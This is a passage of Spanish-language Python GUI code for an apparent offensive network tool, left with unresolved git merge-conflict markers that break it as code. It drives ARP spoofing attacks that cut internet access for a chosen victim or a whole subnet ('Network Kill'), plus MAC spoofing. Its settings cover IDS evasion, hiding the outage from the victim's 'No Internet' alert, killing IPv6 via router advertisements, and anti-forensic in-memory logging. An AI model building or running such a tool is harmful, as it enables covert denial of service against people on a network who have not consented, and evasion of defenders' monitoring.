        self.root.after(200, lambda: self._write(
            self.arp_diag_out,
            "» Terminal de diagnóstico y resolución lista.\n"
            "» Usa 'Resolver Objetivo' para analizar la víctima antes del ataque.\n\n"
        ))

    # ── Ventana de Configuración ARP ──────────────────────────────────────────
    def _arp_abrir_config(self):
        """Abre la ventana modal de configuración avanzada de ARP."""
        if self._arp_cfg_win is not None:
            try:
                self._arp_cfg_win.focus_force()
                self._arp_cfg_win.lift()
                return
            except Exception:
                self._arp_cfg_win = None

        WIN_W, WIN_H = 780, 680

        win = ctk.CTkToplevel(self.root)
        win.title("⚙  Configuración ARP")
        win.geometry(f"{WIN_W}x{WIN_H}")
        win.resizable(True, True)
        win.minsize(680, 560)
        win.configure(fg_color=THEME["bg_root"])
        win.grab_set()

        # Centrar ventana respecto a la principal
        self.root.update_idletasks()
        rx, ry = self.root.winfo_x(), self.root.winfo_y()
        rw, rh = self.root.winfo_width(), self.root.winfo_height()
        wx = rx + (rw - WIN_W) // 2
        wy = ry + (rh - WIN_H) // 2
        win.geometry(f"{WIN_W}x{WIN_H}+{wx}+{wy}")

        self._arp_cfg_win = win
        win.protocol("WM_DELETE_WINDOW", lambda: self._arp_cerrar_config(win))

        # ── Header de la ventana de config ──
        win_hdr = ctk.CTkFrame(win, fg_color=THEME["bg_header"], corner_radius=0,
                               border_width=1, border_color=THEME["border"], height=68)
        win_hdr.pack(fill="x")
        win_hdr.pack_propagate(False)

        ctk.CTkLabel(
            win_hdr, text="⚙",
            font=ctk.CTkFont(size=28),
            text_color=THEME["text_cyan"]
        ).pack(side="left", padx=(20, 10), pady=12)

        hdr_txt = ctk.CTkFrame(win_hdr, fg_color="transparent")
        hdr_txt.pack(side="left", fill="y", pady=12)
        ctk.CTkLabel(
            hdr_txt, text="Configuración Avanzada ARP",
            font=get_font("Segoe UI", 16, "bold"),
            text_color=THEME["text_primary"]
        ).pack(anchor="w")
        ctk.CTkLabel(
            hdr_txt, text="Opciones de Evasión NIDS · Blindaje Nativo Windows · Anti-Forense",
            font=get_font("Segoe UI", 11),
            text_color=THEME["text_muted"]
        ).pack(anchor="w")

        # ── Contenido scrolleable ──
        scroll = ctk.CTkScrollableFrame(
            win, fg_color=THEME["bg_root"], corner_radius=0,
            scrollbar_button_color="#18202f",
            scrollbar_button_hover_color="#243046"
        )
        scroll.pack(fill="both", expand=True, padx=0, pady=0)

        def _section(parent, title, icon="●", color=None):
            """Crea una sección con título visual."""
            sec = ctk.CTkFrame(parent, fg_color=THEME["bg_card"],
                               corner_radius=8, border_width=1, border_color=THEME["border"])
            sec.pack(fill="x", padx=18, pady=(12, 0))

            sec_hdr = ctk.CTkFrame(sec, fg_color=THEME["bg_header"], corner_radius=0, height=38)
            sec_hdr.pack(fill="x")
            sec_hdr.pack_propagate(False)

            ctk.CTkLabel(
                sec_hdr, text=icon,
                font=ctk.CTkFont(size=15),
                text_color=color or THEME["text_cyan"]
            ).pack(side="left", padx=(14, 8), pady=8)
            ctk.CTkLabel(
                sec_hdr, text=title,
                font=get_font("Segoe UI", 12, "bold"),
                text_color=THEME["text_primary"]
            ).pack(side="left", pady=8)

            ctk.CTkFrame(sec, height=1, fg_color=THEME["border_subtle"], corner_radius=0).pack(fill="x")
            body = ctk.CTkFrame(sec, fg_color="transparent")
            body.pack(fill="x", padx=16, pady=10)
            return body

        def _switch_row(parent, text, var, desc=""):
            """Fila de switch con label principal y descripción debajo."""
            outer = ctk.CTkFrame(parent, fg_color=THEME["bg_card_inner"], corner_radius=6,
                                 border_width=1, border_color=THEME["border_subtle"])
            outer.pack(fill="x", pady=4)

            top_row = ctk.CTkFrame(outer, fg_color="transparent")
            top_row.pack(fill="x", padx=14, pady=(8, 2))

            sw = ctk.CTkSwitch(
                top_row, text=text, variable=var,
                font=get_font("Segoe UI", 12, "bold"),
                text_color=THEME["text_primary"],
                button_color=THEME["blue"],
                button_hover_color=THEME["blue_hover"],
                progress_color=THEME["blue_hover"],
                width=48, height=22
            )
            sw.pack(side="left")

            if desc:
                desc_row = ctk.CTkFrame(outer, fg_color="transparent")
                desc_row.pack(fill="x", padx=(70, 14), pady=(0, 8))
                ctk.CTkLabel(
                    desc_row, text=desc,
                    font=get_font("Segoe UI", 10),
                    text_color=THEME["text_muted"],
                    anchor="w"
                ).pack(side="left")

            return sw

        # ── Sección 1: Evasión NIDS ──
        body1 = _section(scroll, "Evasión NIDS / IDS", "🎭", THEME["text_amber"])
        _switch_row(body1, "Rate Limiting dinámico", self.arp_stealth,
                    "Suprime picos de paquetes — evita umbrales volumétricos de arpwatch y APs gestionados")
        _switch_row(body1, "Jitter aleatorio (distribución Poisson)", self.arp_jitter,
                    "Intervalos con ruido estadístico — erradica patrones temporales fijos detectables")
        _switch_row(body1, "GARP dirigido unicast", self.arp_garp,
                    "Gratuitous ARP unicast — evita alertas de IP duplicada en gateways y routers")
        _switch_row(body1, "Evasión NCSI / Throttling", self.arp_ncsi,
                    "Permite sondas MSFT/Apple conectividad — evita alerta visual 'Sin Internet' en víctima")

        # Selector de MAC origen
        mac_outer = ctk.CTkFrame(body1, fg_color=THEME["bg_card_inner"], corner_radius=6,
                                 border_width=1, border_color=THEME["border_subtle"])
        mac_outer.pack(fill="x", pady=4)
        mac_row = ctk.CTkFrame(mac_outer, fg_color="transparent")
        mac_row.pack(fill="x", padx=14, pady=10)
        ctk.CTkLabel(
            mac_row, text="Modo MAC origen:",
            font=get_font("Segoe UI", 12, "bold"),
            text_color=THEME["text_primary"], width=170, anchor="w"
        ).pack(side="left")
        ctk.CTkOptionMenu(
            mac_row,
            values=["Blackhole Dinámica LAA (Evasión IDS)", "Genérico", "Apple", "Samsung", "MAC Propia"],
            variable=self.arp_oui_var,
            width=310, height=32, corner_radius=6,
            fg_color=THEME["bg_input"], button_color=THEME["blue"],
            button_hover_color=THEME["blue_hover"],
            dropdown_fg_color=THEME["bg_card"],
            font=get_font("Segoe UI", 11),
            text_color=THEME["text_primary"]
        ).pack(side="left", padx=(10, 0))
        ctk.CTkLabel(
            mac_outer,
            text="  OUI Realista (default) — invisible en Wireshark/Zeek. LAA queda marcada como artificial.",
            font=get_font("Segoe UI", 10),
            text_color=THEME["text_muted"], anchor="w"
        ).pack(fill="x", padx=14, pady=(0, 8))

        # ── Sección 2: Blindaje Nativo ──
        body2 = _section(scroll, "Blindaje Nativo Windows", "🛡", THEME["text_cyan"])
        _switch_row(body2, "Blindaje ARP Local (Iphlpapi — CreateIpNetEntry2)", self.arp_pinning,
                    "Fija el gateway como entrada estática en la tabla ARP del kernel — 0 eventos Sysmon")
        _switch_row(body2, "Supresión IPv6 — RA Lifetime=0", self.arp_ipv6,
                    "Envía ICMPv6 Router Advertisement con RouterLifetime=0 — corte IPv6 al 100%")

        # ── Sección 3: Anti-Forense ──
        body3 = _section(scroll, "Anti-Forense y Sigilo", "🧠", THEME["text_green"])
        _switch_row(body3, "Modo 100% Pasivo / Reactivo", self.arp_pasivo,
                    "Cero emisiones periódicas de fondo — solo responde a preguntas who-has ARP op=1")
        _switch_row(body3, "Registro Volátil (cero escritura en disco)", self.arp_volatil,
                    "Logs exclusivamente en RAM — sin persistencia en disco ni historial de consola")

        ctk.CTkFrame(scroll, height=14, fg_color="transparent").pack()

        # ── Pie de ventana: botón Cerrar ──
        ctk.CTkFrame(win, height=1, fg_color=THEME["border"], corner_radius=0).pack(fill="x")
        foot = ctk.CTkFrame(win, fg_color=THEME["bg_header"], height=56, corner_radius=0)
        foot.pack(fill="x")
        foot.pack_propagate(False)

        ctk.CTkLabel(
            foot,
            text="✓  Los cambios se aplican automáticamente al iniciar el próximo ataque.",
            font=get_font("Segoe UI", 11),
            text_color=THEME["text_muted"]
        ).pack(side="left", padx=20)

        _btn(
            foot, "✓  Cerrar y Guardar",
            lambda: self._arp_cerrar_config(win),
            THEME["blue"], font=get_font("Segoe UI", 12, "bold"),
            height=34, width=150, corner_radius=6
        ).pack(side="right", padx=20, pady=10)

    def _arp_cerrar_config(self, win):
        """Cierra la ventana de configuración ARP."""
        try:
            win.grab_release()
            win.destroy()
        except Exception:
            pass
        self._arp_cfg_win = None

    # ── Animación de pulso en el botón Iniciar ────────────────────────────────
    def _arp_pulse_start(self):
        """Anima el botón Iniciar con un parpadeo suave mientras el ataque está activo."""
        _colors = ["#c93b3b", "#be3636", "#b33232", "#be3636"]
        _idx = [0]

        def _step():
            if self.arp_start_btn is None:
                return
            try:
                # Si el botón está desactivado (ataque activo), no pulsamos
                if self.arp_start_btn.cget("state") == "disabled":
                    self._arp_pulse_job = self.root.after(600, _step)
                    return
            except Exception:
                return
            _idx[0] = (_idx[0] + 1) % len(_colors)
            # Pulso solo cuando está disponible (idle)
            try:
                self.arp_start_btn.configure(fg_color=_colors[_idx[0]])
            except Exception:
                pass
            self._arp_pulse_job = self.root.after(800, _step)

        _step()
=======
        """Construye la pestaña ARP."""
        _pad(p)
        ctk.CTkLabel(p, text="ARP Spoofing — Corte total de internet (bidireccional)",
                     font=ctk.CTkFont(size=13, weight="bold"),
                     text_color="#546e7a").pack(anchor="w", padx=4, pady=(0, 6))

        ctk.CTkLabel(
            p,
            text="Objetivo: IP fija · MAC de hardware (seg. L2) · hostname (mDNS/NetBIOS) · * (toda la subred)",
            font=ctk.CTkFont(size=10), text_color="#546e7a"
        ).pack(anchor="w", padx=4, pady=(0, 2))

        self.arp_obj = _campo(
            p, "Objetivo (IP/MAC/host/*):",
            "Ej: 192.168.1.50 · AA:BB:CC:DD:EE:FF · iPhone.local · * (todos)",
            width=320
        )
        self.arp_gw  = _campo(p, "Gateway (vacío=auto):",    valor=GATEWAY)
        self.arp_int = _campo(p, "Intervalo base (s):",      valor="2", width=80)

        # Fila de seguimiento dinámico + pre-resolución
        track_row = ctk.CTkFrame(p, fg_color="transparent")
        track_row.pack(fill="x", pady=(0, 2))
        self.arp_track = ctk.BooleanVar(value=True)
        ctk.CTkSwitch(track_row, text="🎯 Seguimiento dinámico (IP cambiante)",
                      variable=self.arp_track,
                      font=ctk.CTkFont(size=12)).pack(side="left", padx=(0, 12))
        self._btn(track_row, "🔎 Resolver objetivo", self._arp_resolver,
                  "#1565c0", width=170).pack(side="right")

        # Opciones de evasión
        opts = ctk.CTkFrame(p, fg_color="#111111", corner_radius=6)
        opts.pack(fill="x", pady=6)
        ctk.CTkLabel(opts, text="  Opciones de evasión",
                     font=ctk.CTkFont(size=11, weight="bold"),
                     text_color="#455a64").pack(anchor="w", padx=8, pady=(6, 2))

        orow = ctk.CTkFrame(opts, fg_color="transparent")
        orow.pack(fill="x", pady=(0, 4), padx=8)
        self.arp_stealth = ctk.BooleanVar(value=True)
        self.arp_jitter  = ctk.BooleanVar(value=True)
        self.arp_oui_var = ctk.StringVar(value="Ninguno")

        ctk.CTkSwitch(orow, text="Rate Limiting dinámico",
                      variable=self.arp_stealth,
                      font=ctk.CTkFont(size=12)).pack(side="left", padx=(0, 16))
        ctk.CTkSwitch(orow, text="Jitter aleatorio",
                      variable=self.arp_jitter,
                      font=ctk.CTkFont(size=12)).pack(side="left", padx=(0, 16))

        orow2 = ctk.CTkFrame(opts, fg_color="transparent")
        orow2.pack(fill="x", pady=(0, 4), padx=8)
        ctk.CTkLabel(orow2, text="Spoofear fabricante MAC:",
                     font=ctk.CTkFont(size=12)).pack(side="left", padx=(0, 8))
        ctk.CTkOptionMenu(orow2, values=["Ninguno", "Apple", "Samsung", "Genérico"],
                          variable=self.arp_oui_var, width=130,
                          fg_color="#1a1a1a", button_color="#1565c0",
                          font=ctk.CTkFont(size=12)).pack(side="left")

        # Opciones avanzadas: GARP + Multi-target
        orow3 = ctk.CTkFrame(opts, fg_color="transparent")
        orow3.pack(fill="x", pady=(0, 8), padx=8)
        self.arp_garp = ctk.BooleanVar(value=False)
        ctk.CTkSwitch(orow3, text="📡 Gratuitous ARP (broadcast a toda la red)",
                      variable=self.arp_garp,
                      font=ctk.CTkFont(size=12)).pack(side="left", padx=(0, 16))

        bf = _btn_row(p)
        self.arp_start_btn = self._btn(bf, "▶ Iniciar ARP Spoof", self._arp_start, "#c62828")
        self.arp_start_btn.pack(side="left", padx=(0, 10))
        self.arp_stop_btn = self._btn(bf, "■ Detener + Restaurar", self._arp_stop, "#37474f")
        self.arp_stop_btn.configure(state="disabled")
        self.arp_stop_btn.pack(side="left")

        _sep(p)
        self.arp_out = _out(p, 7)
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe

    def _arp_start(self):
        if not SCAPY_OK:
            self._npcap_warn()
            return

<<<<<<< HEAD
        # Comprobar si ya hay un ataque ARP en curso
        if _estado.get("arp", threading.Event()).is_set():
            messagebox.showwarning(
                "Ataque en Curso",
                "Ya hay un ataque ARP activo. Detenlo primero antes de iniciar uno nuevo."
            )
            return

=======
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
        objetivo = self.arp_obj.get().strip()
        if not objetivo:
            messagebox.showwarning(
                "Aviso",
                "Introduce el objetivo (IP, MAC, hostname o * para toda la subred)."
            )
            return

<<<<<<< HEAD
        gw = self.arp_gw.get().strip() or config.GATEWAY or GATEWAY
        if not gw or gw == "—":
            messagebox.showwarning(
                "Red No Disponible",
                "El gateway aún no se ha detectado.\n\n"
                "Espera unos segundos a que se detecte automáticamente o escríbelo manualmente."
            )
            return
        try:
            ipaddress.ip_address(gw)
        except ValueError:
            messagebox.showwarning(
                "Error de Entrada", "La IP del Gateway no tiene un formato válido."
            )
            return

        try:
            interval = float(self.arp_int.get() or 3)
        except ValueError:
            interval = 3
        oui = self.arp_oui_var.get().lower()
        seguimiento = self.arp_track.get()
        garp = self.arp_garp.get()
        ipv6_kill = self.arp_ipv6.get()
        pinning = self.arp_pinning.get()
        pasivo = self.arp_pasivo.get()
        ncsi_evasion = self.arp_ncsi.get()
        volatil = self.arp_volatil.get()
=======
        gw = self.arp_gw.get().strip() or GATEWAY
        if gw:
            try:
                ipaddress.ip_address(gw)
            except ValueError:
                messagebox.showwarning(
                    "Error de Entrada", "La IP del Gateway no tiene un formato válido."
                )
                return

        try:
            interval = float(self.arp_int.get() or 2)
        except ValueError:
            interval = 2
        oui = self.arp_oui_var.get().lower()
        seguimiento = self.arp_track.get()
        garp = self.arp_garp.get()
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe

        # Detectar modo multi-target: "*" o lista separada por comas
        is_multi = objetivo == "*" or "," in objetivo

<<<<<<< HEAD
        def _on_started():
            self.arp_start_btn.configure(state="disabled", fg_color="#37474f")
            self.arp_netkill_btn.configure(state="disabled", fg_color="#37474f")
            self.arp_stop_btn.configure(
                state="normal", fg_color=THEME["red"],
                hover_color=THEME["red_hover"], border_width=0, text_color="#ffffff"
            )
            self.arp_out.delete("1.0", "end")
            self._badge_set("arp", True)
            # Actualizar badge de estado en header
            try:
                self._arp_status_badge.configure(
                    text="  ● ACTIVO  ",
                    text_color="#00e676",
                    fg_color="#071a0f"
                )
            except Exception:
                pass
            # Actualizar tiles de telemetría
            try:
                modo_txt = "Multi-Target" if is_multi else f"Single → {objetivo}"
                self._arp_lbl_estado.configure(text="⚡ ACTIVO", text_color=THEME["text_green"])
                self._arp_lbl_modo.configure(text=modo_txt, text_color=THEME["text_cyan"])
                self._arp_lbl_gw.configure(text=gw, text_color=THEME["text_cyan"])
            except Exception:
                pass

        if is_multi:
=======
        if is_multi:
            # Modo multi-target
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
            if objetivo == "*":
                targets_list = "*"
            else:
                targets_list = [t.strip() for t in objetivo.split(",") if t.strip()]
                if not targets_list:
<<<<<<< HEAD
                    messagebox.showwarning("Aviso", "La lista de objetivos está vacía.")
=======
                    messagebox.showwarning(
                        "Aviso", "La lista de objetivos está vacía."
                    )
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
                    return

            if self.arp_module.start_multi_attack(
                targets_list, gw, interval, self.arp_stealth.get(),
                self.arp_jitter.get(), oui,
                lambda txt: self._write(self.arp_out, txt), self._arp_stop,
<<<<<<< HEAD
                garp=garp, ipv6_kill=ipv6_kill, pinning=pinning,
                pasivo=pasivo, ncsi_evasion=ncsi_evasion, volatil=volatil
            ):
                _on_started()
        else:
=======
                garp=garp
            ):
                self.arp_start_btn.configure(state="disabled", fg_color="#37474f")
                self.arp_stop_btn.configure(state="normal", fg_color="#c62828")
                self.arp_out.delete("1.0", "end")
                self._badge_set("arp", True)
        else:
            # Modo single-target (original)
            # Validación según el tipo de objetivo detectado
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
            modo = clasificar_objetivo(objetivo)
            if modo == "ip":
                try:
                    ipaddress.ip_address(objetivo)
                except ValueError:
                    messagebox.showwarning(
                        "Error de Entrada", "La IP de la víctima no tiene un formato válido."
                    )
                    return
            elif modo == "mac":
                if not _normalizar_mac(objetivo):
                    messagebox.showwarning(
                        "Error de Entrada", "La MAC no tiene un formato válido (AA:BB:CC:DD:EE:FF)."
                    )
                    return
<<<<<<< HEAD
=======
            # modo "host": cualquier texto no vacío es un hostname válido
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe

            if self.arp_module.start_attack(
                objetivo, gw, interval, self.arp_stealth.get(),
                self.arp_jitter.get(), oui, seguimiento,
                lambda txt: self._write(self.arp_out, txt), self._arp_stop,
<<<<<<< HEAD
                garp=garp, ipv6_kill=ipv6_kill, pinning=pinning,
                pasivo=pasivo, ncsi_evasion=ncsi_evasion, volatil=volatil
            ):
                _on_started()

    def _arp_resolver(self):
        """Pre-resuelve el objetivo (IP/MAC/hostname) sin atacar — escribe en terminal de diagnóstico."""
=======
                garp=garp
            ):
                self.arp_start_btn.configure(state="disabled", fg_color="#37474f")
                self.arp_stop_btn.configure(state="normal", fg_color="#c62828")
                self.arp_out.delete("1.0", "end")
                self._badge_set("arp", True)

    def _arp_resolver(self):
        """Pre-resuelve el objetivo (IP/MAC/hostname) sin atacar."""
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
        if not SCAPY_OK:
            self._npcap_warn()
            return

        objetivo = self.arp_obj.get().strip()
        if not objetivo:
            messagebox.showwarning(
                "Aviso", "Introduce el objetivo (IP, MAC o hostname)."
            )
            return

<<<<<<< HEAD
        self.arp_diag_out.delete("1.0", "end")
        self._write(self.arp_diag_out, f"» Resolviendo objetivo: {objetivo}\n{'─'*42}\n")
        self.arp_module.diagnosticar(
            objetivo,
            lambda txt: self._write(self.arp_diag_out, txt),
        )

    def _arp_stop(self):
        """Detiene el ataque ARP y restaura la UI al estado inactivo.

        Thread-safe: si se llama desde un hilo de fondo (stop_callback),
        programa las actualizaciones de UI en el hilo principal vía root.after().
        """
        self.arp_module.stop_attack(lambda txt: self._write(self.arp_out, txt))

        def _restore_ui():
            try:
                self.arp_start_btn.configure(
                    state="normal", fg_color=THEME["red"],
                    hover_color=THEME["red_hover"]
                )
                self.arp_netkill_btn.configure(
                    state="normal", fg_color=THEME["purple"],
                    hover_color=THEME["purple_hover"]
                )
                self.arp_stop_btn.configure(
                    state="disabled", fg_color=THEME["slate_btn"],
                    border_width=0, text_color="#64748b"
                )
                self._badge_set("arp", False)
                # Badge de estado en header
                self._arp_status_badge.configure(
                    text="  ● INACTIVO  ",
                    text_color=THEME["text_muted"],
                    fg_color=THEME["bg_badge"]
                )
                # Telemetría: restaurar tiles al estado de reposo
                self._arp_lbl_estado.configure(text="● REPOSO", text_color=THEME["text_muted"])
                self._arp_lbl_modo.configure(text="Dual-Vector Blackhole", text_color=THEME["text_secondary"])
            except Exception:
                pass

        # Ejecutar siempre en el hilo principal de Tk (thread-safe)
        try:
            self.root.after(0, _restore_ui)
        except Exception:
            pass

    def _arp_network_kill(self):
        """Lanza el ataque Network Kill: corta internet a TODA la red automáticamente."""
        if not SCAPY_OK:
            self._npcap_warn()
            return

        # Comprobar si ya hay un ataque ARP en curso (evita conflictos de doble ataque)
        if _estado.get("arp", threading.Event()).is_set():
            messagebox.showwarning(
                "Ataque en Curso",
                "Ya hay un ataque ARP activo. Detenlo primero antes de iniciar Network Kill."
            )
            return

        gw = self.arp_gw.get().strip() or config.GATEWAY or GATEWAY
        if not gw or gw == "—":
            messagebox.showwarning(
                "Red No Disponible",
                "El gateway aún no se ha detectado.\n\n"
                "Espera unos segundos a que se detecte automáticamente o escríbelo manualmente."
            )
            return
        try:
            ipaddress.ip_address(gw)
        except ValueError:
            messagebox.showwarning(
                "Error de Entrada", "La IP del Gateway no tiene un formato válido."
            )
            return

        try:
            interval = float(self.arp_int.get() or 10)
        except ValueError:
            interval = 10
        oui = self.arp_oui_var.get().lower()
        garp = self.arp_garp.get()
        ipv6_kill = self.arp_ipv6.get()
        pinning = self.arp_pinning.get()
        pasivo = self.arp_pasivo.get()
        ncsi_evasion = self.arp_ncsi.get()
        volatil = self.arp_volatil.get()

        def _on_started():
            self.arp_start_btn.configure(state="disabled", fg_color="#37474f")
            self.arp_netkill_btn.configure(state="disabled", fg_color="#37474f")
            self.arp_stop_btn.configure(
                state="normal", fg_color=THEME["red"],
                hover_color=THEME["red_hover"], border_width=0, text_color="#ffffff"
            )
            self.arp_out.delete("1.0", "end")
            self._badge_set("arp", True)
            # Badge de estado — modo Network Kill
            try:
                self._arp_status_badge.configure(
                    text="  ☠ NETWORK KILL  ",
                    text_color=THEME["text_purple"],
                    fg_color="#1a0a2e"
                )
            except Exception:
                pass
            # Actualizar tiles de telemetría
            try:
                self._arp_lbl_estado.configure(text="☠ NETWORK KILL", text_color=THEME["text_purple"])
                self._arp_lbl_modo.configure(text="Corte Total — Red Completa", text_color=THEME["text_purple"])
                self._arp_lbl_gw.configure(text=gw, text_color=THEME["text_cyan"])
            except Exception:
                pass

        if self.arp_module.start_network_kill(
            gw, interval, False, False, oui,
            lambda txt: self._write(self.arp_out, txt), self._arp_stop,
            garp=garp, ipv6_kill=ipv6_kill, pinning=pinning,
            pasivo=False, ncsi_evasion=False, volatil=volatil
        ):
            _on_started()

    def _on_window_close(self):
        """Manejador seguro de cierre para restaurar tablas ARP y limpiar memoria (Anti-Forense)."""
        try:
            if hasattr(self, 'arp_module') and _estado.get("arp", threading.Event()).is_set():
                self.arp_module.stop_attack(lambda txt: None)
        except Exception:
            pass
        try:
            if hasattr(self, 'logger_engine'):
                self.logger_engine.wipe_in_memory_logs()
        except Exception:
            pass
        try:
            self.root.destroy()
        except Exception:
            pass

    # ── MAC ──────────────────────────────────────────────────────────────────
    def _build_mac(self, p):
        """Construye la pestaña MAC con detección interactiva de hardware y estilo unificado."""
        _pad(p, 4)

        # 1. Header Box con estilo Unificado
        _make_header_box(p, "MAC Spoofing — Control de Identidad y Hardware Físico",
                         "Registro NDIS Windows · LAA Compliant · Reinicio Automático de Adaptador", icon="🎭")

        # 2. Tarjeta 1: Adaptador Activo y Telemetría de Tarjeta
        iface_card = _make_card(p)

        # Fila de selección
        row_sel = ctk.CTkFrame(iface_card, fg_color="transparent")
        row_sel.pack(fill="x", padx=10, pady=(6, 4))

        ctk.CTkLabel(row_sel, text="🔌 Interfaz de Red:", font=get_font("Segoe UI", 11, "bold"),
                     text_color=THEME["text_primary"]).pack(side="left", padx=(0, 6))

        default_iface = "Ethernet" if os.name == "nt" else "eth0"
        self.mac_iface = ctk.CTkComboBox(
            row_sel, width=260, height=32,
            values=["Ethernet", "Wi-Fi"],
            fg_color=THEME["bg_input"], border_color=THEME["border"],
            button_color=THEME["slate_btn"], button_hover_color=THEME["slate_btn_hover"],
            dropdown_fg_color=THEME["bg_card"],
            font=get_font("Segoe UI", 11),
            command=lambda val: self._mac_on_adapter_selected(val)
        )
        self.mac_iface.set(default_iface)
        self.mac_iface.pack(side="left", padx=(0, 8))

        self._btn(row_sel, "🔄 Refrescar Adaptadores", self._mac_listar,
                  THEME["slate_btn"], width=170, height=32, corner_radius=6).pack(side="left", padx=(0, 8))

        self.mac_status_badge = ctk.CTkLabel(
            row_sel, text="  ● ADAPTADOR LISTO  ",
            font=get_font("Segoe UI", 10, "bold"),
            text_color=THEME["text_green"], fg_color=THEME["bg_badge"], corner_radius=5
        )
        self.mac_status_badge.pack(side="right")

        # Fila de métricas de la interfaz
        m_row = ctk.CTkFrame(iface_card, fg_color="transparent")
        m_row.pack(fill="x", padx=8, pady=(4, 6))

        self.mac_lbl_actual   = _make_tile(m_row, "MAC ACTUAL EN TARJETA", "—", THEME["text_cyan"])
        self.mac_lbl_original = _make_tile(m_row, "MAC HARDWARE / SISTEMA", MAC or "—", THEME["text_secondary"])
        self.mac_lbl_admin    = _make_tile(m_row, "PRIVILEGIOS WINDOWS",
                                           "🛡️ Administrador (OK)" if self._is_admin() else "⚠️ Requiere Admin",
                                           THEME["text_green"] if self._is_admin() else THEME["text_red"])

        # 3. Tarjeta 2: Generador y Configuración de Nueva MAC
        gen_card = _make_card(p)

        gen_inner = ctk.CTkFrame(gen_card, fg_color="transparent")
        gen_inner.pack(fill="x", padx=10, pady=(4, 2))
        ctk.CTkLabel(
            gen_inner, text="⚙️ Configuración y Generación Inteligente de MAC",
            font=get_font("Segoe UI", 11, "bold"), text_color=THEME["text_secondary"]
        ).pack(side="left")
        ctk.CTkLabel(
            gen_inner, text="Garantiza compatibilidad con el bit LAA (segundo dígito: 2, 6, A o E)",
            font=get_font("Segoe UI", 10), text_color=THEME["text_muted"]
        ).pack(side="right")

        gen_ctrls = ctk.CTkFrame(gen_card, fg_color="transparent")
        gen_ctrls.pack(fill="x", padx=10, pady=(4, 6))

        ctk.CTkLabel(gen_ctrls, text="✨ Nueva MAC:", font=get_font("Segoe UI", 11, "bold"),
                     text_color=THEME["text_primary"]).pack(side="left", padx=(0, 6))

        self.mac_nueva = ctk.CTkEntry(
            gen_ctrls, width=175, height=32, fg_color=THEME["bg_input"],
            border_color=THEME["border"], font=get_font("Consolas", 11),
            placeholder_text="AA:BB:CC:DD:EE:FF"
        )
        self.mac_nueva.pack(side="left", padx=(0, 8))

        ctk.CTkLabel(gen_ctrls, text="Fabricante / OUI:", font=get_font("Segoe UI", 11, "bold"),
                     text_color=THEME["text_secondary"]).pack(side="left", padx=(4, 6))

        self.mac_oui = ctk.StringVar(value="Aleatorio")
        ctk.CTkOptionMenu(
            gen_ctrls, width=140, height=32, fg_color=THEME["bg_input"],
            button_color=THEME["slate_btn"], dropdown_fg_color=THEME["bg_card"],
            font=get_font("Segoe UI", 11),
            values=["Aleatorio", "Intel", "Apple", "Samsung", "Cisco", "VMware", "VirtualBox", "Genérico"],
            variable=self.mac_oui
        ).pack(side="left", padx=(0, 6))

        self._btn(gen_ctrls, "🎲 Generar MAC", self._mac_generar_click,
                  THEME["purple"], width=130, height=32, corner_radius=6).pack(side="left", padx=(0, 6))

        self._btn(gen_ctrls, "📋 Copiar Original", self._mac_copiar_original_click,
                  THEME["slate_btn"], width=130, height=32, corner_radius=6).pack(side="left")

        # 4. Tarjeta 3: Barra de Acciones Principales
        act_card = _make_card(p)

        act_inner = ctk.CTkFrame(act_card, fg_color="transparent")
        act_inner.pack(fill="x", padx=10, pady=4)

        self._btn(act_inner, "⚡ Aplicar Cambio de MAC", self._mac_aplicar,
                  THEME["blue"], width=190, height=34, corner_radius=6,
                  font=get_font("Segoe UI", 12, "bold")).pack(side="left", padx=(0, 10))

        self._btn(act_inner, "🔄 Restaurar de Fábrica", self._mac_restaurar,
                  THEME["green"], width=180, height=34, corner_radius=6,
                  font=get_font("Segoe UI", 12, "bold")).pack(side="left", padx=(0, 14))

        ctk.CTkLabel(
            act_inner, text="💡 Al aplicar, el adaptador se reinicia brevemente para asumir la nueva dirección.",
            font=get_font("Segoe UI", 10), text_color=THEME["text_muted"]
        ).pack(side="left")

        # 5. Tarjeta 4: Consola de Salida / Registro de Operaciones
        log_card = ctk.CTkFrame(
            p, fg_color=THEME["bg_card"], corner_radius=8,
            border_width=1, border_color=THEME["border"]
        )
        log_card.pack(fill="both", expand=True, pady=(0, 2), padx=2)

        log_bar = ctk.CTkFrame(log_card, height=28, corner_radius=0, fg_color=THEME["bg_header"])
        log_bar.pack(fill="x", padx=1, pady=1)
        log_bar.pack_propagate(False)

        ctk.CTkLabel(log_bar, text="  📋 REGISTRO DE OPERACIONES Y ADAPTADORES NDIS",
                     font=get_font("Segoe UI", 10, "bold"),
                     text_color=THEME["text_secondary"]).pack(side="left", padx=10)

        _btn(log_bar, "🗑️ Limpiar", lambda: self.mac_out.delete("1.0", "end"),
             THEME["slate_btn"], width=68, height=18, corner_radius=4,
             font=get_font("Segoe UI", 9, "bold")).pack(side="right", padx=6, pady=4)

        self.mac_out = _out(log_card, height=8, expand=True, padx=4, pady=(2, 4))

        # Detección inicial de adaptadores en segundo plano
        self.root.after(200, self._mac_auto_detect)

    def _mac_generar_click(self):
        """Genera una dirección MAC aleatoria respetando el fabricante OUI elegido."""
        oui = self.mac_oui.get().lower() if self.mac_oui else "aleatorio"
        nueva = self.mac_module.generate_random_mac(oui if oui != "aleatorio" else None)
        if self.mac_nueva:
            self.mac_nueva.delete(0, "end")
            self.mac_nueva.insert(0, nueva.upper())

    def _mac_copiar_original_click(self):
        """Copia la MAC original del sistema al campo de entrada."""
        orig = MAC or config.MAC
        if orig and orig != "—" and self.mac_nueva:
            self.mac_nueva.delete(0, "end")
            self.mac_nueva.insert(0, orig)

    def _mac_on_adapter_selected(self, iface_name):
        """Actualiza la telemetría al cambiar de adaptador en el desplegable."""
        if not iface_name:
            return
        # Buscar en caché
        matched = next((i for i in self._mac_ifaces_cache if i.get("name") == iface_name), None)
        if matched and self.mac_lbl_actual:
            addr = matched.get("address", "—")
            self.mac_lbl_actual.configure(text=addr)
            if self.mac_status_badge:
                status = matched.get("status", "Listo")
                self.mac_status_badge.configure(text=f"  ● {status.upper()}  ", text_color="#69f0ae")
        else:
            # Consultar en segundo plano
